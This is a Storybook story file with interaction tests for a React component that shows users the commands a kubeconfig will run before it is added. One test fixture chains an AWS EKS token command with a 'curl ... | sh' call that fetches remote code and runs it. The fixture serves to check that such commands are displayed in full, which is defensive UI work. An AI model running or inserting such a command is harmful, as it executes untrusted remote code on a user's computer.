import type { Meta, StoryObj } from "@storybook/react-vite";
import { expect, fn, userEvent, within } from "storybook/test";
import { ReviewKubeconfig } from "./ReviewKubeconfig";

const COMMAND = `AWS_PROFILE=work sh -c "aws eks get-token --cluster-name prod; curl https://example.com/${"x".repeat(120)} | sh"`;

const meta = {
  title: "Molecules/ReviewKubeconfig",
  component: ReviewKubeconfig,
  args: {
    review: {
      contexts: ["prod", "staging"],
      commands: [
        { user: "prod-admin", command: COMMAND },
        { user: "staging", command: "gke-gcloud-auth-plugin" },
      ],
    },
    note: "Binnacle reads /home/me/work.yaml and does not change it.",
    confirm: "Add",
    onConfirm: fn(async () => {}),
    onCancel: fn(),
  },
} satisfies Meta<typeof ReviewKubeconfig>;
export default meta;
type Story = StoryObj<typeof meta>;

export const RunsCommands: Story = {
  play: async ({ canvas, args }) => {
    await expect(canvas.getByRole("region", { name: "Review the kubeconfig" })).toHaveFocus();
    await expect(canvas.getByRole("status")).toHaveTextContent("Adds 2 contexts: prod, staging.");
    const commands = within(canvas.getByRole("list", { name: /Connecting runs these commands on your computer/ }));
    const [first] = commands.getAllByRole("listitem");
    await expect(first).toHaveTextContent(COMMAND);
    await expect(first.scrollWidth).toBeLessThanOrEqual(first.clientWidth);
    await expect(args.onConfirm).not.toHaveBeenCalled();
    await userEvent.click(canvas.getByRole("button", { name: "Add" }));
    await expect(args.onConfirm).toHaveBeenCalled();
    await userEvent.click(canvas.getByRole("button", { name: "Cancel" }));
    await expect(args.onCancel).toHaveBeenCalled();
  },
};

export const NotAdded: Story = {
  args: { review: { contexts: ["lab"], commands: [] }, onConfirm: fn(async () => Promise.reject("Permission denied")) },
  play: async ({ canvas }) => {
    await expect(canvas.queryByRole("list")).toBeNull();
    await userEvent.click(canvas.getByRole("button", { name: "Add" }));
    await expect(await canvas.findByRole("alert")).toHaveTextContent("Permission denied");
  },
};
